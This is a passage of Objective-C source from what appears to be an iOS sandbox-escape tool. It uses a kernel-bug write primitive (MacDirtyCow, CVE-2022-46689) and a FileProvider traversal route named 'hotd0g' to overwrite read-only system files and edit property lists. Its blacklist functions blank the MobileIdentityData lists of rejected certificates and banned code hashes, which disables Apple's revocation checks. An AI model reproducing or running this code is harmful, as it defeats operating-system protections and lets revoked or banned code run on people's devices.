        int fd = open(path.fileSystemRepresentation, O_RDWR | O_CLOEXEC);
        if (fd < 0) {
            int e = errno;
            if (e == EACCES || e == EPERM) {
                // Target inode is read-only; replace it atomically in the same
                // directory when the lease allows directory writes.
                BOOL replaced = mdc_overwrite_by_replace(path, offset, data, backupExisting, error);
                if (replaced) summary = @"atomic replace (read-only inode) · read-back verified";
                return replaced;
            }
            if (error) *error = mdc_posix_error([NSString stringWithFormat:@"open %@ O_RDWR", path], e);
            return NO;
        }

        struct stat st;
        if (fstat(fd, &st) != 0) {
            int e = errno;
            close(fd);
            if (error) *error = mdc_posix_error([NSString stringWithFormat:@"fstat %@", path], e);
            return NO;
        }
        if (!S_ISREG(st.st_mode)) {
            close(fd);
            if (error) {
                *error = [NSError errorWithDomain:MDCErrorDomain
                                             code:EINVAL
                                         userInfo:@{ NSLocalizedDescriptionKey:
                                             [NSString stringWithFormat:@"%@ is not a regular file", path] }];
            }
            return NO;
        }

        uint64_t targetSize = (uint64_t)st.st_size;
        if (offset > targetSize || (uint64_t)total > targetSize - offset) {
            close(fd);
            if (error) {
                *error = [NSError errorWithDomain:MDCErrorDomain
                                             code:EFBIG
                                         userInfo:@{ NSLocalizedDescriptionKey:
                                             [NSString stringWithFormat:
                                              @"Overwrite cannot grow %@ (file %llu bytes, need offset %llu + %lu)",
                                              path, (unsigned long long)targetSize,
                                              (unsigned long long)offset, (unsigned long)total] }];
            }
            return NO;
        }

        NSData *old = nil;
        if (backupExisting) {
            NSError *readErr = nil;
            old = mdc_raw_read(path, &readErr);
            if (!old) {
                close(fd);
                if (error) *error = readErr;
                return NO;
            }
            NSError *backupErr = nil;
            if (!mdc_save_backup_raw(path, old, &backupErr)) {
                close(fd);
                if (error) *error = backupErr;
                return NO;
            }
        }

        // Rollback snapshot for the exact range, independent of whether a
        // persistent backup was requested.
        NSMutableData *rollback = [NSMutableData dataWithLength:total];
        if (!rollback || !mdc_pread_exact(fd, rollback.mutableBytes, total, (off_t)offset)) {
            int e = errno;
            close(fd);
            if (error) *error = mdc_posix_error([NSString stringWithFormat:@"pread rollback snapshot %@", path], e);
            return NO;
        }

        uint32_t chunks = 0;
        uint32_t retries = 0;
        uint64_t done = 0;
        while (done < total) {
            size_t chunk = (size_t)((total - done < MDC_OVERWRITE_CHUNK_SIZE)
                                    ? (total - done) : MDC_OVERWRITE_CHUNK_SIZE);
            BOOL chunkOK = NO;

            // Same shape as MacDirtyCow's overwrite_file(): 0x4000-byte chunk
            // writes with two attempts each. A failed chunk rolls the whole
            // range back to the snapshot.
            for (int attempt = 0; attempt < MDC_OVERWRITE_CHUNK_RETRIES; attempt++) {
                if (attempt > 0) retries++;
                if (!mdc_pwrite_all(fd, src + done, chunk, (off_t)(offset + done))) {
                    continue;
                }
                if (fsync(fd) != 0 && errno != EINVAL) {
                    continue;
                }
                NSMutableData *verify = [NSMutableData dataWithLength:chunk];
                if (!verify) continue;
                if (!mdc_pread_exact(fd, verify.mutableBytes, chunk, (off_t)(offset + done))) {
                    continue;
                }
                if (memcmp(verify.bytes, src + done, chunk) == 0) {
                    chunkOK = YES;
                    break;
                }
            }

            if (!chunkOK) {
                (void)mdc_pwrite_all(fd, rollback.bytes, total, (off_t)offset);
                (void)fsync(fd);
                close(fd);
                if (error) {
                    *error = [NSError errorWithDomain:MDCErrorDomain
                                                 code:EIO
                                             userInfo:@{ NSLocalizedDescriptionKey:
                                                 [NSString stringWithFormat:
                                                  @"Overwrite of %@ failed at 0x%llx after %d attempts; range rolled back",
                                                  path, (unsigned long long)(offset + done),
                                                  MDC_OVERWRITE_CHUNK_RETRIES] }];
                }
                return NO;
            }
            chunks++;
            done += chunk;
        }

        (void)fsync(fd);
        close(fd);
        summary = [NSString stringWithFormat:@"%u×0x%x chunks · %u retries · %lu bytes · read-back verified",
                   chunks, MDC_OVERWRITE_CHUNK_SIZE, retries, (unsigned long)total];
        return YES;
    });

    if (ok) {
        g_lastOverwrite = summary ?: @"";
        mdc_log(@"escape overwrite %@ @0x%llx (%lu bytes) · %@ · via %@",
                path, (unsigned long long)offset, (unsigned long)total,
                g_lastOverwrite, g_lastVia);
    }
    [g_lock unlock];
    return ok;
}

BOOL mdc_overwrite_file(NSString *path, NSData *data, BOOL backupExisting) {
    return mdc_overwrite_range(path, 0, data, backupExisting);
}

bool mdc_overwrite_fd(int fd, off_t file_offset, const void *data, size_t length) {
    mdc_ensure_init();
    if (fd < 0 || !data || length == 0 || file_offset < 0) {
        [g_lock lock];
        mdc_set_error_locked(@"mdc_overwrite_fd: invalid descriptor, offset or buffer");
        [g_lock unlock];
        return false;
    }

    char pathbuf[PATH_MAX];
    if (fcntl(fd, F_GETPATH, pathbuf) != 0) {
        int e = errno;
        [g_lock lock];
        mdc_set_error_locked([NSString stringWithFormat:@"mdc_overwrite_fd: F_GETPATH failed: %s (errno %d)",
                              strerror(e), e]);
        [g_lock unlock];
        return false;
    }
    NSString *path = [NSString stringWithUTF8String:pathbuf];
    if (!path.length) {
        [g_lock lock];
        mdc_set_error_locked(@"mdc_overwrite_fd: descriptor path is not UTF-8");
        [g_lock unlock];
        return false;
    }

    // Same call shape as CVE-2022-46689's unaligned_copy_switch_race(): an fd,
    // an offset, bytes, and a length. The live lease supplies write access.
    NSData *bytes = [NSData dataWithBytesNoCopy:(void *)data length:length freeWhenDone:NO];
    return mdc_overwrite_range(path, (uint64_t)file_offset, bytes, NO);
}

BOOL mdc_backup_file(NSString *path) {
    mdc_ensure_init();
    [g_lock lock];
    mdc_clear_error_locked();
    BOOL ok = mdc_perform_with_access(path, ^BOOL(NSError **error) {
        NSError *readErr = nil;
        NSData *old = mdc_raw_read(path, &readErr);
        if (!old) {
            if (error) *error = readErr;
            return NO;
        }
        return mdc_save_backup_raw(path, old, error);
    });
    if (ok) mdc_log(@"backup %@ (%@)", path, mdc_backup_path_for(path));
    [g_lock unlock];
    return ok;
}

BOOL mdc_restore_file(NSString *path) {
    mdc_ensure_init();
    [g_lock lock];
    mdc_clear_error_locked();
    NSError *err = nil;
    NSData *backup = mdc_load_backup_raw(path, &err);
    [g_lock unlock];
    if (!backup) {
        [g_lock lock];
        mdc_set_error_locked(err.localizedDescription ?: @"mdc_restore_file: no backup");
        [g_lock unlock];
        return NO;
    }
    BOOL ok = mdc_write_file(path, backup, NO);
    if (ok) {
        [g_lock lock];
        mdc_log(@"restore %@ (%lu bytes via %@)", path, (unsigned long)backup.length, g_lastVia);
        [g_lock unlock];
    }
    return ok;
}

#pragma mark - Property lists

NSDictionary *mdc_read_plist(NSString *path) {
    NSData *data = mdc_read_file(path);
    if (!data) return nil;

    NSError *err = nil;
    id plist = [NSPropertyListSerialization propertyListWithData:data
                                                         options:NSPropertyListImmutable
                                                          format:NULL
                                                           error:&err];
    if (![plist isKindOfClass:[NSDictionary class]]) {
        [g_lock lock];
        mdc_set_error_locked(err.localizedDescription ?: @"mdc_read_plist: root is not a dictionary");
        [g_lock unlock];
        return nil;
    }
    return (NSDictionary *)plist;
}

BOOL mdc_write_plist(NSString *path, NSDictionary *plist, BOOL binary, BOOL backupExisting) {
    if (![plist isKindOfClass:[NSDictionary class]]) {
        [g_lock lock];
        mdc_set_error_locked(@"mdc_write_plist: root must be a dictionary");
        [g_lock unlock];
        return NO;
    }
    NSError *err = nil;
    NSPropertyListFormat format = binary ? NSPropertyListBinaryFormat_v1_0 : NSPropertyListXMLFormat_v1_0;
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:plist
                                                              format:format
                                                             options:0
                                                               error:&err];
    if (!data) {
        [g_lock lock];
        mdc_set_error_locked(err.localizedDescription ?: @"mdc_write_plist: serialization failed");
        [g_lock unlock];
        return NO;
    }
    return mdc_write_file(path, data, backupExisting);
}

BOOL mdc_set_plist_key(NSString *path, NSString *keyPath, id value, BOOL backupExisting) {
    mdc_ensure_init();
    if (!keyPath.length) {
        [g_lock lock];
        mdc_set_error_locked(@"Set plist key: empty key path");
        [g_lock unlock];
        return NO;
    }

    NSArray<NSString *> *parts = [keyPath componentsSeparatedByString:@"."];
    [g_lock lock];
    mdc_clear_error_locked();
    BOOL ok = mdc_perform_with_access(path, ^BOOL(NSError **error) {
        NSError *readErr = nil;
        NSData *old = mdc_raw_read(path, &readErr);
        if (!old) {
            if (error) *error = readErr;
            return NO;
        }

        NSPropertyListFormat format = NSPropertyListBinaryFormat_v1_0;
        NSError *parseErr = nil;
        id parsed = [NSPropertyListSerialization propertyListWithData:old
                                                              options:NSPropertyListMutableContainers
                                                               format:&format
                                                                error:&parseErr];
        if (![parsed isKindOfClass:[NSMutableDictionary class]]) {
            if (error) {
                *error = parseErr ?: [NSError errorWithDomain:MDCErrorDomain
                                                          code:EINVAL
                                                      userInfo:@{ NSLocalizedDescriptionKey:
                                                          @"Set plist key: root is not a dictionary" }];
            }
            return NO;
        }

        NSMutableDictionary *root = (NSMutableDictionary *)parsed;
        NSMutableDictionary *cursor = root;
        for (NSUInteger i = 0; i + 1 < parts.count; i++) {
            NSString *segment = parts[i];
            id next = cursor[segment];
            NSMutableDictionary *child = nil;
            if ([next isKindOfClass:[NSDictionary class]]) {
                child = [next mutableCopy];
            } else if (next == nil) {
                child = [NSMutableDictionary dictionary];
            } else {
                if (error) {
                    *error = [NSError errorWithDomain:MDCErrorDomain
                                                 code:EINVAL
                                             userInfo:@{ NSLocalizedDescriptionKey:
                                                 [NSString stringWithFormat:@"Set plist key: %@ is not a dictionary", segment] }];
                }
                return NO;
            }
            cursor[segment] = child;
            cursor = child;
        }

        NSString *leaf = parts.lastObject;
        if (value) cursor[leaf] = value;
        else [cursor removeObjectForKey:leaf];

        NSError *serializeErr = nil;
        NSData *out = [NSPropertyListSerialization dataWithPropertyList:root
                                                                 format:format
                                                                options:0
                                                                  error:&serializeErr];
        if (!out) {
            if (error) *error = serializeErr;
            return NO;
        }

        if (backupExisting) {
            NSError *backupErr = nil;
            if (!mdc_save_backup_raw(path, old, &backupErr)) {
                if (error) *error = backupErr;
                return NO;
            }
        }
        return mdc_raw_write(path, out, error);
    });
    if (ok) {
        mdc_log(@"plist key %@ %@ on %@ via %@", keyPath, value ? @"set" : @"removed",
                path, g_lastVia);
    }
    [g_lock unlock];
    return ok;
}

#pragma mark - Certificate blacklist preset

static NSArray<NSString *> *mdc_blacklist_paths(void) {
    return @[
        @"/private/var/db/MobileIdentityData/Rejections.plist",
        @"/private/var/db/MobileIdentityData/AuthListBannedUpps.plist",
        @"/private/var/db/MobileIdentityData/AuthListBannedCdHashes.plist",
    ];
}

static NSData *mdc_empty_plist_data(void) {
    return [NSPropertyListSerialization dataWithPropertyList:@{}
                                                      format:NSPropertyListXMLFormat_v1_0
                                                     options:0
                                                       error:nil];
}

static BOOL mdc_plist_is_empty_dictionary(NSData *data) {
    if (!data.length) return NO;
    id plist = [NSPropertyListSerialization propertyListWithData:data
                                                         options:NSPropertyListImmutable
                                                          format:NULL
                                                           error:nil];
    return [plist isKindOfClass:[NSDictionary class]] && [(NSDictionary *)plist count] == 0;
}

static BOOL mdc_error_is_missing(NSString *error) {
    if (!error.length) return NO;
    return [error localizedCaseInsensitiveContainsString:@"No such file"] ||
           [error localizedCaseInsensitiveContainsString:@"ENOENT"] ||
           [error localizedCaseInsensitiveContainsString:@"not found"];
}

static void mdc_release_extension(int64_t handle) {
    if (handle < 0) return;
    typedef int (*release_fn)(int64_t);
    static release_fn release;
    if (!release) release = (release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release) (void)release(handle);
}

// Last-resort path for /private/var/db/MobileIdentityData when MDC/KAMUI cannot
// reach it: hotd0g's synthetic carrier + FileProvider traversal/fid route.
static NSData *mdc_hotdog_read_path(NSString *path) {
    NSString *dir = path.stringByDeletingLastPathComponent;
    int64_t h = wq_hotdog_token(dir);
    if (h < 0) h = wq_hotdog_token(path);
    if (h < 0) return nil;
    NSData *result = nil;
    NSError *err = nil;
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        struct stat st;
        if (fstat(fd, &st) == 0 && S_ISREG(st.st_mode) && st.st_size <= (off_t)kMDCMaxReadBytes) {
            NSMutableData *out = [NSMutableData dataWithLength:(NSUInteger)st.st_size];
            ssize_t got = read(fd, out.mutableBytes, out.length);
            if (got >= 0) {
                out.length = (NSUInteger)got;
                result = out;
            }
        }
        close(fd);
    } else {
        err = mdc_posix_error([NSString stringWithFormat:@"hotd0g open %@", path], errno);
    }
    mdc_release_extension(h);
    (void)err;
    return result;
}

static BOOL mdc_hotdog_write_path(NSString *path, NSData *data) {
    NSString *dir = path.stringByDeletingLastPathComponent;
    int64_t h = wq_hotdog_token(dir);
    if (h < 0) h = wq_hotdog_token(path);
    if (h < 0) return NO;
    int fd = -1;
    repeat_retry:;
    fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd < 0 && errno == EINTR) goto repeat_retry;
    if (fd < 0) {
        mdc_release_extension(h);
        return NO;
    }
    BOOL ok = YES;
    const uint8_t *bytes = (const uint8_t *)data.bytes;
    NSUInteger left = data.length;
    while (left > 0) {
        ssize_t n = write(fd, bytes, left);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { ok = NO; break; }
        bytes += n; left -= (NSUInteger)n;
    }
    if (ok && fsync(fd) != 0) ok = NO;
    close(fd);
    mdc_release_extension(h);
    return ok;
}

static NSData *mdc_blacklist_read(NSString *path, NSString **outError) {
    NSData *data = mdc_read_file(path);
    if (data) return data;
    NSString *mdcErr = mdc_last_error();
    NSData *hd = mdc_hotdog_read_path(path);
    if (hd) {
        mdc_log(@"blacklist read %@ via hotd0g", path.lastPathComponent);
        return hd;
    }
    if (outError) {
        NSString *err = mdcErr.length ? mdcErr : @"unreadable";
        if (wq_hotdog_status().length) err = [err stringByAppendingFormat:@"; hotd0g: %@", wq_hotdog_status()];
        *outError = err;
    }
    return nil;
}

static BOOL mdc_blacklist_write(NSString *path, NSData *data, NSString **outVia) {
    if (mdc_write_file(path, data, NO)) {
        if (outVia) *outVia = mdc_last_via() ?: @"mdc";
        return YES;
    }
    if (mdc_hotdog_write_path(path, data)) {
        mdc_log(@"blacklist write %@ via hotd0g", path.lastPathComponent);
        if (outVia) *outVia = @"hotd0g";
        return YES;
    }
    if (outVia) *outVia = @"";
    return NO;
}

NSArray<NSDictionary<NSString *, id> *> *mdc_blacklist_status(void) {
    mdc_ensure_init();
    NSMutableArray<NSDictionary<NSString *, id> *> *rows = [NSMutableArray array];
    BOOL active = mdc_status().active;

    for (NSString *path in mdc_blacklist_paths()) {
        NSString *name = path.lastPathComponent;
        if (!active) {
            // A hotd0g/AirLift route can still reach the directory even when MDC is closed.
            NSString *err = nil;
            NSData *hd = mdc_hotdog_read_path(path);
            if (hd) {
                [rows addObject:@{
                    @"path": path, @"name": name,
                    @"exists": @YES, @"empty": @(mdc_plist_is_empty_dictionary(hd)), @"backup": @(mdc_has_backup(path)),
                    @"size": @(hd.length), @"detail": @"read via hotd0g (escape closed)",
                }];
            } else {
                [rows addObject:@{
                    @"path": path, @"name": name,
                    @"exists": @NO, @"empty": @NO, @"backup": @(mdc_has_backup(path)), @"size": @0,
                    @"detail": @"Escape is not open; hotd0g could not read it",
                }];
            }
            (void)err;
            continue;
        }

        NSString *err = nil;
        NSData *data = mdc_blacklist_read(path, &err);
        BOOL exists = data != nil;
        BOOL empty = exists && mdc_plist_is_empty_dictionary(data);
        BOOL backup = mdc_has_backup(path);
        NSString *detail = @"";
        if (!exists) {
            detail = mdc_error_is_missing(err) ? @"file not present (Clear will create an empty plist)" : (err ?: @"unreadable");
        }
        [rows addObject:@{
            @"path": path,
            @"name": name,
            @"exists": @(exists),
            @"empty": @(empty),
            @"backup": @(backup),
            @"size": @(data.length),
            @"detail": detail,
        }];
    }
    return rows;
}

NSArray<NSDictionary<NSString *, id> *> *mdc_blacklist_clear(void) {
    mdc_ensure_init();
    NSMutableArray<NSDictionary<NSString *, id> *> *results = [NSMutableArray array];
    NSData *blank = mdc_empty_plist_data();
    if (!blank.length) {
        for (NSString *path in mdc_blacklist_paths()) {
            [results addObject:@{
                @"path": path, @"name": path.lastPathComponent,
                @"ok": @NO, @"status": @"could not build empty plist",
            }];
        }
        return results;
    }

    for (NSString *path in mdc_blacklist_paths()) {
        NSString *name = path.lastPathComponent;
        NSString *readErr = nil;
        NSData *current = mdc_blacklist_read(path, &readErr);
        if (current && mdc_plist_is_empty_dictionary(current)) {
            [results addObject:@{
                @"path": path, @"name": name,
                @"ok": @YES, @"status": @"already an empty plist",
                @"via": @"existing", @"bytes": @0,
            }];
            continue;
        }

        // Preserve a real pre-existing file once. A missing file has no backup.
        if (current && !mdc_has_backup(path)) {
            NSError *bakErr = nil;
            if (!mdc_save_backup_raw(path, current, &bakErr)) {
                [results addObject:@{
                    @"path": path, @"name": name,
                    @"ok": @NO, @"status": [NSString stringWithFormat:@"backup failed: %@", bakErr.localizedDescription ?: @"unknown"],
                }];
                continue;
            }
        }

        BOOL wasMissing = (current == nil);
        NSMutableData *payload = [blank mutableCopy];
        if (current && payload.length < current.length) {
            NSUInteger pad = current.length - payload.length;
            NSMutableData *newlines = [NSMutableData dataWithLength:pad];
            memset(newlines.mutableBytes, '\n', pad);
            [payload appendData:newlines];
        }

        BOOL ok = NO;
        NSString *status = nil;
        NSString *via = @"";
        if (current && payload.length <= current.length && mdc_status().active) {
            ok = mdc_overwrite_file(path, payload, NO);
            via = mdc_last_via();
            if (ok) {
                status = [NSString stringWithFormat:@"blank plist written by page overwrite (%lu bytes)", (unsigned long)payload.length];
            } else {
                NSString *overwriteError = mdc_last_error();
                mdc_log(@"blacklist %@: page overwrite failed (%@); trying write fallback", name, overwriteError);
            }
        }
        if (!ok) {
            // mdc_raw_write opens with O_CREAT, so missing files are created here.
            ok = mdc_blacklist_write(path, payload, &via);
            if (ok) {
                status = wasMissing
                    ? @"created empty plist (file was absent)"
                    : [NSString stringWithFormat:@"blank plist written (%lu bytes)", (unsigned long)payload.length];
            } else {
                status = mdc_last_error().length ? mdc_last_error() : @"write failed (no MDC or hotd0g access)";
            }
        }

        [results addObject:@{
            @"path": path, @"name": name,
            @"ok": @(ok), @"status": status ?: @"",
            @"via": via ?: @"",
            @"created": @(wasMissing),
            @"bytes": @(payload.length),
        }];
        mdc_log(@"blacklist %@: %s · %@", name, ok ? "cleared" : "failed", status ?: @"");
    }

    return results;
}

NSArray<NSDictionary<NSString *, id> *> *mdc_blacklist_restore(void) {
    mdc_ensure_init();
    NSMutableArray<NSDictionary<NSString *, id> *> *results = [NSMutableArray array];

    for (NSString *path in mdc_blacklist_paths()) {
        NSString *name = path.lastPathComponent;
        if (!mdc_has_backup(path)) {
            [results addObject:@{
                @"path": path, @"name": name,
                @"ok": @NO, @"status": @"no backup",
            }];
            continue;
        }
        BOOL ok = NO;
        NSString *via = @"";
        if (mdc_status().active) {
            ok = mdc_restore_file(path);
            if (ok) via = mdc_last_via() ?: @"mdc";
        }
        if (!ok) {
            NSError *err = nil;
            NSData *backup = mdc_load_backup_raw(path, &err);
            if (backup) {
                ok = mdc_blacklist_write(path, backup, &via);
            }
            if (!ok) {
                [results addObject:@{
                    @"path": path, @"name": name,
                    @"ok": @NO, @"status": err.localizedDescription ?: (mdc_last_error() ?: @"restore failed"),
                }];
                mdc_log(@"blacklist %@: restore failed", name);
                continue;
            }
        }
        [results addObject:@{
            @"path": path, @"name": name,
            @"ok": @(ok),
            @"status": ok ? @"restored from backup" : mdc_last_error(),
            @"via": via ?: @"",
        }];
        mdc_log(@"blacklist %@: %s", name, ok ? "restored" : "restore failed");
    }
    return results;
}
